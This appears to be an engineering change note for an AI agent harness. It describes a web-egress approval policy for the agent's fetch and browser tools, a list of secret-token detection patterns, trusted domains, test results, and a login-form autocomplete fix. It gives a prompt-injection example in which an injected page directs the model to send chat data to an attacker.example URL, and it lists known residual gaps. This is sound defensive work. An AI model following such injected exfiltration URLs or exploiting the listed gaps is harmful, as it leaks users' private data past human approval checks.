# Web egress autonomy (decision 1) + KeePassXC-friendly login - patches 70 and 71 (STAGED, not live in dev yet)

Status: staged in titan-browser/files/odysseus-patches.py. Applies cleanly to a clean tree and is idempotent (second
run: "already patched"). NOT applied to the dev Odysseus yet, because the overnight eval chain is still running
(an edit there reloads uvicorn and breaks the running task). It gets applied together with the other staged patches
once the chain is done; then I'll run a live dev check and take screenshots.

## What changes
Before:
- After any web, mail or browser result entered a turn, Odysseus asked you to approve the first `web_fetch`. In the
  eval runs that was 280 approval cards.
- `br_open` (the agent browser, which can carry data out in a URL just as well) was never checked.

Now `web_fetch` and `br_open` share one policy (src/titan_egress.py, hooked into ToolRunSecurityContext):

| situation | result |
|---|---|
| secret in the URL / search query (sk-, hf_, ghp_, github_pat_, glpat-, xox*, AKIA, AIza, ya29., JWT, private key, AGE-SECRET-KEY, bearer, ?api_key=/password=..., or the exact value of a secret env var - plain, url-encoded, base64) | **always asks**, even untainted, even after "allow the rest" |
| no web content in the turn yet | unchanged (runs) |
| exact URL was in your message or an earlier result (search hit, link on a page) | runs |
| private data in the turn (mail_read/mail_list, vault, chats, other READ_PRIVATE tools, the open email, uploaded files) and the URL is new | asks |
| new plain URL (public host name, http(s), no credentials, short query, no opaque blob) on a site you named in the chat or on the trusted list (Wikipedia, python.org, GitHub, kernel.org, MDN, arXiv, BBC, ...) | runs |
| anything else (other sites, IPs, LAN names, long/opaque URLs) | asks (Odysseus's normal exact approval card) |
| API-token (delegated) runs | strict upstream policy, unchanged |

Why a trusted list and not "any plain URL": an injected page can tell the model to open
`https://attacker.example/collect?d=<something from the chat>`. Plain text in a path or query can't be told apart
from a normal URL. Upstream's own test caught my first draft here (it allowed that), so the rule was tightened.
On the listed sites, page authors can't see per-request access logs; echo services (httpbin), paste sites, reader
proxies, user-hosted pages (github.io, readthedocs.io) and Hugging Face (repo owners see download stats) are
deliberately not on it. Setting `titan_web_trusted_domains` adds sites; `titan_web_autonomy=false` switches the
allowance off (secret check and br_open check stay).

Patch 71: on first-run setup and sign-up, the login page's password field becomes `new-password`, so KeePassXC-Browser
offers to generate and save it. Sign-in already had proper `username` / `current-password` / `one-time-code` fields
(autofill works; KeePassXC can also hold the TOTP for Odysseus's 2FA).

## Measured on the eval traffic (policy_replay.py -> policy_replay.txt)
All 1,257 recorded web_fetch/br_open calls from the eval runs, replayed as if the turn were tainted (strictest case):
- 227 of the 280 calls that needed an approval card would now run without one (-81% approval clicks);
- 53 would still ask: the trap tasks (LAN IP 192.168.1.1, the r.jina.ai reader service, httpbin.org) and sites not on
  the list (history.com, investopedia, a wikipedia mirror);
- 116 calls that ran then would ask under taint. Most were br_open in turns with no web content yet, where nothing
  changes; the rest were the same trap/unknown-site cases. Before, br_open was never checked at all.
url_provenance.py: 496 of 1,112 opened URLs had been seen before (prompt or earlier result); the rest were written by
the model from memory, mostly on big reference sites. That's why "seen links only" would have removed just 27% of
the cards.

## Tests
- tests-egress.txt: 38 new tests, all pass. Covered: search hits, links from fetched pages, the 9 unusual-URL kinds,
  untainted turns unchanged, private-data turns, user-written URLs, 7 secret formats + env secrets (plain, encoded,
  base64; the reason never repeats the secret), secrets in search queries, URL batches, autonomy off, other tools
  unchanged, the trusted list (also suffix tricks such as wikipedia.org.attacker.net), the setting, API-token runs.
- tests-regression.txt: the 79 upstream/titan test files that touch this code, run on a clean patched tree with and
  without patch 70. The failure sets are identical: 47 failures that were there before, none new. The first draft
  failed 3 upstream tests (the attacker.example case, and API-token runs) - both fixed, see above.
- thin loop (patch 69 parallel reads): br_open now never joins a parallel batch behind another call, because its
  decision depends on earlier results (same rule as web_fetch).

## Not verified yet
- A live run in the dev Odysseus (after the eval chain). Screenshots of an approval card with the new reason will be
  added then.
- Residual risks, by design: a web_search query can still carry chat text to the search engines (only secrets are
  caught there); data inside a URL that a page itself linked passes as "seen"; the trusted list is a judgment call.
  A wider secret-scanner rule set (e.g. gitleaks' ~150 rules) would need a new dependency in the image - a possible
  later upgrade.

Files: titan-browser/files/odysseus-patches.py (patches 70, 71: src/tool_capabilities.py, src/settings.py,
src/titan_harness/thin.py, static/login.html, new src/titan_egress.py + tests/test_titan_egress.py).
